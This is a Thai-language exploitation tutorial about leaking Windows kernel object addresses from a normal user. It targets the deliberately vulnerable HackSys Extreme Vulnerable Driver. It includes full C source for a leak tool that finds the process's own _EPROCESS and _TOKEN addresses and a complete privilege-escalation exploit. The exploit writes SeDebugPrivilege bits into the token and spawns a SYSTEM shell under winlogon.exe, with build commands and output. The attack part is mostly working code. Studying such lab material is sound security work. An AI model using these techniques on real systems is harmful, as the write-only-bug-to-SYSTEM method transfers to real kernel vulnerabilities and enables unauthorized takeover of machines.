---
title: Kernel Address Leaks
order: 50
draft: true
description: user ธรรมดาถาม address ของ object ใน Kernel ได้จาก Windows เอง และ แค่นั้นก็พอให้บัคที่ "เขียนได้อย่างเดียว" กลายเป็น SYSTEM
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-data-only/kernel-address-leaks/cover.png
downloads:
  - name: win-kernel-address-leaks.zip
    url: /downloads/pwnbook/windows/win-kernel-address-leaks.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ทุก exploit ฝั่ง `Kernel` ของเราเริ่มด้วยบรรทัดเดียวกันหมดเลยครับ

```c
EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
u64 nt = (u64)drivers[0];
```

และ ผมไม่เคยอธิบายเลยว่าทำไม Windows ถึงยอมบอก address ของ `Kernel` ให้เราง่ายขนาดนี้ 555 บทนี้มาดูกันครับว่า

1. มีอะไรอีกบ้างที่ user ธรรมดาถามได้
2. ของที่ถามได้ **มากกว่าแค่ base ของ `nt`** เอาไปทำอะไรได้

แล้วเราจะปิดท้ายด้วย exploit ที่ใช้บัค Arbitrary Write ของ `HEVD` แบบ **เขียนอย่างเดียว ไม่อ่านสักครั้ง** ซึ่งใกล้กับบัคจริงมากกว่าบทก่อน ๆ ครับ

----
# 3 วิธีถาม

```c title="leak.c" collapse={12-30} {51,64,68}
// leak.c : ถาม address ของ Kernel จาก user mode (Medium Integrity Level)
#include <stdio.h>
#include <stdlib.h>
#include <windows.h>
#include <psapi.h>

#define SystemModuleInformation         11
#define SystemExtendedHandleInformation 64

typedef LONG (WINAPI *NtQuerySystemInformation_t)(ULONG, PVOID, ULONG, PULONG);

typedef struct {
    HANDLE Section;
    PVOID  MappedBase;
    PVOID  ImageBase;
    ULONG  ImageSize, Flags;
    USHORT LoadOrderIndex, InitOrderIndex, LoadCount, OffsetToFileName;
    UCHAR  FullPathName[256];
} MODULE_ENTRY;
typedef struct { ULONG Count; MODULE_ENTRY Modules[1]; } MODULE_INFO;

typedef struct {
    PVOID     Object;                   // address ของ object ใน Kernel
    ULONG_PTR UniqueProcessId;
    ULONG_PTR HandleValue;
    ULONG     GrantedAccess;
    USHORT    CreatorBackTraceIndex, ObjectTypeIndex;
    ULONG     HandleAttributes, Reserved;
} HANDLE_ENTRY;
typedef struct { ULONG_PTR Count, Reserved; HANDLE_ENTRY Handles[1]; } HANDLE_INFO;

NtQuerySystemInformation_t NtQuerySystemInformation;

void *query(ULONG class) {
    ULONG size = 0x10000, need = 0;
    void *buf = malloc(size);
    while (NtQuerySystemInformation(class, buf, size, &need) == 0xC0000004L) {   // STATUS_INFO_LENGTH_MISMATCH
        size *= 2;
        buf = realloc(buf, size);
    }
    return buf;
}

// หา address ใน Kernel ของ object ที่ handle ของเราชี้อยู่
PVOID object_of(HANDLE h) {
    HANDLE_INFO *info = query(SystemExtendedHandleInformation);
    PVOID obj = NULL;
    for (ULONG_PTR i = 0; i < info->Count; i++)
        if (info->Handles[i].UniqueProcessId == GetCurrentProcessId() &&
            info->Handles[i].HandleValue == (ULONG_PTR)h)
            obj = info->Handles[i].Object;
    free(info);
    return obj;
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NtQuerySystemInformation = (NtQuerySystemInformation_t)
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

    // [1] EnumDeviceDrivers
    LPVOID drivers[1024];
    DWORD  needed;
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    printf("[1] EnumDeviceDrivers        : nt = %p\n", drivers[0]);

    // [2] SystemModuleInformation
    MODULE_INFO *mods = query(SystemModuleInformation);
    printf("[2] SystemModuleInformation  : %lu modules\n", mods->Count);
    for (ULONG i = 0; i < mods->Count; i++) {
        char *name = (char *)mods->Modules[i].FullPathName + mods->Modules[i].OffsetToFileName;
        if (i < 2 || !_stricmp(name, "HEVD.sys"))
            printf("      %p  %s\n", mods->Modules[i].ImageBase, name);
    }

    // [3] SystemExtendedHandleInformation
    HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, GetCurrentProcessId());
    HANDLE token;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    printf("[3] SystemExtendedHandleInformation (pid %lu)\n", GetCurrentProcessId());
    printf("      our _EPROCESS = %p   (handle %p)\n", object_of(proc), proc);
    printf("      our _TOKEN    = %p   (handle %p)\n", object_of(token), token);

    puts("press enter to exit");
    getchar();
    return 0;
}
```

```text title="cmd (student)" {4,9,13,14}
C:\pwn\hevd> whoami
ec2amaz-ah2ed2b\student

C:\pwn\hevd> leak.exe
[1] EnumDeviceDrivers        : nt = FFFFF80261218000
[2] SystemModuleInformation  : 139 modules
      FFFFF80261218000  ntoskrnl.exe
      FFFFF80261020000  hal.dll
      FFFFF80267470000  HEVD.sys
[3] SystemExtendedHandleInformation (pid 4836)
      our _EPROCESS = FFFFA2075132B080   (handle 00000000000000EC)
      our _TOKEN    = FFFF80021BD05060   (handle 00000000000000F0)
```

ทั้งหมดนี้รันจาก `student` ที่เป็น user ธรรมดานะครับ

| | API | ได้อะไร |
|:---|:---|:---|
| `[1]` | `EnumDeviceDrivers` | base ของ `Driver` ทุกตัว (ตัวแรกคือ `ntoskrnl.exe`) |
| `[2]` | `NtQuerySystemInformation` class `11` (`SystemModuleInformation`) | base, ขนาด และ **ชื่อไฟล์** ของ `Driver` ทุกตัว |
| `[3]` | `NtQuerySystemInformation` class `64` (`SystemExtendedHandleInformation`) | **address ใน `Kernel` ของ object ที่ handle ทุกตัวในระบบชี้อยู่** |

`[1]` กับ `[2]` ให้ข้อมูลเดียวกันครับ แต่ `[2]` มีชื่อมาด้วย เราเลยหา base ของ `HEVD.sys` ได้โดยไม่ต้องเดา

ตัวที่น่าสนใจจริง ๆ คือ `[3]` ครับ

## handle → address

ทุกครั้งที่เราเปิดอะไรสักอย่าง (ไฟล์, Process, `Token`, Event) Windows จะสร้าง object ไว้ใน `Kernel` แล้วให้ **handle** เรามาเป็นตัวเลขเล็ก ๆ อย่าง `0xEC` เพื่อไม่ให้เรารู้ว่า object จริงอยู่ที่ไหน

แต่ `SystemExtendedHandleInformation` คืน **ตารางของ handle ทุกตัวในเครื่อง** มาให้ และ แต่ละแถวมี field ชื่อ `Object` ซึ่งก็คือ address จริงของ object นั้น

```c
for (i = 0; i < info->Count; i++)
    if (info->Handles[i].UniqueProcessId == GetCurrentProcessId() &&
        info->Handles[i].HandleValue == (ULONG_PTR)h)
        obj = info->Handles[i].Object;
```

เพราะฉะนั้นแล้วถ้าอยากรู้ว่า `_TOKEN` ของตัวเองอยู่ที่ไหน ก็แค่ `OpenProcessToken` ให้ได้ handle มา แล้วไปหาแถวของ handle นั้นในตาราง

เช็คกับ `WinDbg` ครับ (รอบนี้ผมรัน `leak.exe` จาก Administrator ค้างไว้ แล้วเอา address ที่ได้ไปถาม)

```text title="WinDbg" {1,2,4}
lkd> dt nt!_EPROCESS FFFFA207515430C0 UniqueProcessId ImageFileName
   +0x440 UniqueProcessId : 0x00000000`00000cdc Void
   +0x5a8 ImageFileName   : [15]  "kleak.exe"
lkd> dt nt!_TOKEN FFFF80021A7168F0 Privileges.Present
   +0x040 Privileges         :
      +0x000 Present            : 0x0000001e`73deff20
```

`0xcdc` = `3292` ตรงกับ PID ที่โปรแกรมพิมพ์ และ ชื่อไฟล์ก็ถูก address ที่ได้มาเป็นของจริงครับ

# ทำไม Windows ถึงยอมบอก

เพราะ Windows มองว่า "user ที่ login อยู่บนเครื่อง" กับ "โค้ดที่ไม่น่าไว้ใจ" เป็นคนละระดับกันครับ สิ่งที่ใช้แบ่งคือ **`Integrity Level`**

| Integrity Level | ใคร | ถาม address ของ `Kernel` ได้ไหม |
|:---|:---|:---|
| `Low` / `AppContainer` | sandbox ของ browser, โปรแกรมจาก Store | ไม่ได้ (ตามเอกสาร ผมไม่ได้ทดลอง) |
| `Medium` | โปรแกรมทั่วไปของ user ธรรมดา (`student` ของเรา) | **ได้** |
| `High` | Administrator ที่กด "Run as administrator" | ได้ |

เพราะฉะนั้นแล้ว `KASLR` ของ Windows ถูกออกแบบมากัน **การโจมตีจากใน sandbox** เป็นหลักครับ ถ้าเรารันโค้ดได้ใน `Medium` แล้ว base ของ `nt` ไม่ใช่ความลับ

> [!WARNING] Windows 11 24H2
> Microsoft ประกาศว่าตั้งแต่ `24H2` API กลุ่มนี้จะคืน address ให้เฉพาะ Process ที่มี `SeDebugPrivilege` ครับ ซึ่ง user ธรรมดาไม่มี ผมไม่มีเครื่อง `24H2` ให้ลอง แต่ถ้าเป็นแบบนั้น exploit จาก `Medium` ต้องกลับไปพึ่งบัคประเภท [Memory Disclosure](/pwnbook/windows/kernel-data-only/hevd-memory-disclosure/) เหมือนคนที่อยู่ใน sandbox

เมื่อก่อนมีวิธี leak อีกเยอะกว่านี้มากครับ เช่นผ่านตารางของ `win32k` หรือ object ของ GDI ซึ่ง Microsoft ทยอยปิดไปทีละตัวตลอดช่วง Windows 10 repo [windows_kernel_address_leaks](https://github.com/sam-b/windows_kernel_address_leaks) รวบรวมไว้เป็นตารางว่าตัวไหนใช้ได้ถึงรุ่นไหน (ผมไม่ได้ลองตัวอื่นนอกจาก 3 ตัวในบทนี้)

# บัคที่เขียนได้อย่างเดียว

กลับมาที่บัคของเราครับ บท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) เราใช้บัคตัวเดียวทำได้ทั้ง `read64` และ `write64` เพราะ `HEVD` ใจดีมาก

แต่บัคจริงส่วนใหญ่ **เขียนได้อย่างเดียว** ครับ ไม่มีทางอ่าน `Kernel` ออกมา ลองนึกว่าถ้าเราไม่มี `read64` exploit เดิมจะพังตรงไหน

```flow title="exploit เดิม ถ้าไม่มี read64"
! read64 | PsInitialSystemProcess | หา `_EPROCESS` ของ `System` ไม่ได้
! read64 | ไล่ ActiveProcessLinks | หา `_EPROCESS` ของเราไม่ได้
! read64 | Token ของ System | ไม่รู้ว่าจะเขียนค่าอะไร
write64 | Token ของเรา | ไม่รู้ว่าจะเขียนที่ไหน
```

พังทุกขั้นเลยครับ 555 แต่ถ้าเอาสิ่งที่เรียนในบทนี้กับบท [Token Privileges](/pwnbook/windows/kernel-data-only/hevd-token-privileges/) มารวมกัน

| ต้องรู้อะไร | เดิมใช้ | ตอนนี้ใช้ |
|:---|:---|:---|
| `_TOKEN` ของเราอยู่ที่ไหน | `read64` ไล่จาก `System` | `SystemExtendedHandleInformation` |
| จะเขียนค่าอะไร | `read64` ค่า `Present` ของ `System` | **ไม่ต้องอ่าน** เรารู้ค่าของตัวเองจาก `GetTokenInformation` แล้วบวก bit ที่อยากได้เข้าไปเอง |

```flow title="exploit ใหม่ : ไม่มี read64 เลย"
OpenProcessToken | handle ของ `Token` เรา | API ปกติ
NtQuerySystemInformation | handle → address ของ `_TOKEN` | leak
GetTokenInformation | privilege ที่มีอยู่ตอนนี้ (`0x200800000`) | API ปกติ
* write64 | `_TOKEN + 0x40` = ค่าเดิม + bit 20 | `Present` มี `SeDebugPrivilege`
* write64 | `_TOKEN + 0x48` = ค่าเดิม + bit 20 | `Enabled` เปิดใช้
+ winlogon.exe | สร้าง Process ลูก | `SYSTEM`
```

รอบนี้ผมเพิ่ม **แค่ bit เดียว** ด้วยครับ (bit 20 = `SeDebugPrivilege`) ไม่ได้เอาทุก privilege เหมือนบทก่อน

# Exploit

```c title="exploit.c" collapse={54-67} {78,93,94}
// exploit.c : HEVD Arbitrary Write แบบ "เขียนอย่างเดียว" + handle leak (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <tlhelp32.h>

#define IOCTL_ARBITRARY_WRITE 0x22200B
#define SystemExtendedHandleInformation 64

#define OFF_PRESENT 0x40                // _TOKEN.Privileges.Present
#define OFF_ENABLED 0x48                // _TOKEN.Privileges.Enabled
#define SE_DEBUG    (1ULL << 20)        // SeDebugPrivilege

typedef unsigned long long u64;
typedef LONG (WINAPI *NtQuerySystemInformation_t)(ULONG, PVOID, ULONG, PULONG);
typedef struct {
    PVOID     Object;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR HandleValue;
    ULONG     GrantedAccess;
    USHORT    CreatorBackTraceIndex, ObjectTypeIndex;
    ULONG     HandleAttributes, Reserved;
} HANDLE_ENTRY;
typedef struct { ULONG_PTR Count, Reserved; HANDLE_ENTRY Handles[1]; } HANDLE_INFO;
typedef struct { u64 *What; u64 *Where; } WRITE_WHAT_WHERE;

HANDLE hevd;

// ใช้บัคแค่ทางเดียว : เขียนค่าของเราลง Kernel (ไม่มี read64 แล้ว)
void write64(u64 addr, u64 value) {
    WRITE_WHAT_WHERE req = { &value, (u64 *)addr };
    DWORD ret;
    DeviceIoControl(hevd, IOCTL_ARBITRARY_WRITE, &req, sizeof(req), NULL, 0, &ret, NULL);
}

u64 object_of(HANDLE h) {
    NtQuerySystemInformation_t query = (NtQuerySystemInformation_t)
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");
    ULONG size = 0x10000, need = 0;
    HANDLE_INFO *info = malloc(size);
    u64 obj = 0;
    while (query(SystemExtendedHandleInformation, info, size, &need) == 0xC0000004L) {
        size *= 2;
        info = realloc(info, size);
    }
    for (ULONG_PTR i = 0; i < info->Count; i++)
        if (info->Handles[i].UniqueProcessId == GetCurrentProcessId() &&
            info->Handles[i].HandleValue == (ULONG_PTR)h)
            obj = (u64)info->Handles[i].Object;
    free(info);
    return obj;
}

DWORD find_winlogon(void) {
    DWORD pid = 0, my_session = 0, session = 0;
    PROCESSENTRY32 pe = { sizeof(pe) };
    ProcessIdToSessionId(GetCurrentProcessId(), &my_session);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    for (BOOL ok = Process32First(snap, &pe); ok; ok = Process32Next(snap, &pe)) {
        if (_stricmp(pe.szExeFile, "winlogon.exe")) continue;
        ProcessIdToSessionId(pe.th32ProcessID, &session);
        if (!pid || session == my_session) pid = pe.th32ProcessID;
    }
    CloseHandle(snap);
    return pid;
}

int main(int argc, char **argv) {
    hevd = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                       GENERIC_READ | GENERIC_WRITE, 0, NULL,
                       OPEN_EXISTING, 0, NULL);
    if (hevd == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    // [1] _TOKEN ของเราอยู่ที่ไหน : ถามจาก handle table
    HANDLE token;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    u64 my_token = object_of(token);
    printf("[+] our _TOKEN = %llx\n", my_token);
    if (!my_token) { puts("[-] leak failed"); return 1; }

    // [2] privilege ที่เรามีอยู่แล้ว : ถามจาก user mode ได้เลย
    DWORD len = 0;
    GetTokenInformation(token, TokenPrivileges, NULL, 0, &len);
    TOKEN_PRIVILEGES *tp = malloc(len);
    GetTokenInformation(token, TokenPrivileges, tp, len, &len);
    u64 mask = 0;
    for (DWORD i = 0; i < tp->PrivilegeCount; i++)
        mask |= 1ULL << tp->Privileges[i].Luid.LowPart;
    printf("[+] our Present = %llx\n", mask);

    // [3] เขียน 2 ครั้ง : เพิ่มแค่ bit ของ SeDebugPrivilege
    write64(my_token + OFF_PRESENT, mask | SE_DEBUG);
    write64(my_token + OFF_ENABLED, mask | SE_DEBUG);
    printf("[+] wrote %llx\n", mask | SE_DEBUG);

    if (argc > 1 && !strcmp(argv[1], "priv")) { system("whoami /priv"); return 0; }

    // [4] เหมือนบท Token Privileges : ให้ winlogon.exe เป็นพ่อของ Process ใหม่
    DWORD  pid = find_winlogon();
    HANDLE parent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pid);
    if (!parent) { printf("[-] OpenProcess failed: %lu\n", GetLastError()); return 1; }
    printf("[+] opened winlogon.exe (pid %lu)\n", pid);

    SIZE_T size = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &size);
    STARTUPINFOEXW si = { 0 };
    si.StartupInfo.cb = sizeof(si);
    si.StartupInfo.lpDesktop = L"winsta0\\default";
    si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(size);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
    UpdateProcThreadAttribute(si.lpAttributeList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                              &parent, sizeof(parent), NULL, NULL);

    PROCESS_INFORMATION pi;
    wchar_t cmd[260];
    mbstowcs(cmd, argc > 1 ? argv[1] : "cmd.exe", 260);
    if (!CreateProcessW(NULL, cmd, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                        NULL, L"C:\\", &si.StartupInfo, &pi)) {
        printf("[-] CreateProcess failed: %lu\n", GetLastError()); return 1;
    }
    printf("[+] child of winlogon started (pid %lu)\n", pi.dwProcessId);
    return 0;
}
```

```text title="Developer Command Prompt"
C:\pwn\hevd> cl exploit.c advapi32.lib
```

ลองดูแค่ privilege ก่อนครับ

```text title="cmd (student)" {2,3,4,6}
C:\pwn\hevd> exploit.exe priv
[+] our _TOKEN = ffff80021b6586f0
[+] our Present = 200800000
[+] wrote 200900000

SeDebugPrivilege              Debug programs                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

`0x200800000` กลายเป็น `0x200900000` ต่างกันแค่ bit เดียว และ `whoami /priv` มี `SeDebugPrivilege` โผล่ขึ้นมา 1 บรรทัดครับ

![system](/images/pwnbook/windows/kernel-data-only/kernel-address-leaks/leak-system.png "student ถาม address จาก Windows เขียน 2 ครั้ง แล้วได้ SYSTEM")

จาก `student` ไปถึง `nt authority\system` โดยที่ exploit **ไม่ได้อ่าน memory ของ `Kernel` เลยสักครั้ง** ใช้ leak 1 ครั้ง กับ write 2 ครั้ง (16 byte) ครับ!

> [!NOTE]
> ในบท Token Privileges ผมเขียนไว้ว่ายังไม่ได้ลองเปิดแค่ bit 20 บทนี้คือการลองครับ ใช้ได้จริง

# สรุป

- user ธรรมดา (`Medium Integrity Level`) ถาม base ของ `Driver` ทุกตัว และ address ของ object หลัง handle ทุกตัวได้จาก `NtQuerySystemInformation`
- `KASLR` ของ Windows กันโค้ดใน sandbox (`Low` / `AppContainer`) เป็นหลัก และ Microsoft ประกาศว่าจะเข้มขึ้นใน `24H2`
- handle leak ให้ address ของ `_TOKEN` และ `_EPROCESS` ของตัวเอง โดยไม่ต้องมี `read64`
- บัคที่เขียนได้อย่างเดียว + handle leak + `Privileges` = `SYSTEM`

# อ้างอิง

- [windows_kernel_address_leaks](https://github.com/sam-b/windows_kernel_address_leaks) ของ sam-b
- [Taking Windows 10 Kernel Exploitation to the Next Level](https://www.blackhat.com/docs/us-17/wednesday/us-17-Schenk-Taking-Windows-10-Kernel-Exploitation-To-The-Next-Level%E2%80%93Leveraging-Write-What-Where-Vulnerabilities-In-Creators-Update.pdf) ของ Morten Schenk

รายการอ้างอิงในบทนี้ผมตามมาจาก [WinPwn](https://github.com/leesh3288/WinPwn) ของ leesh3288 ซึ่งรวม resource ของ Windows pwn ไว้เยอะมากครับ

ประมาณนี้ครับ!
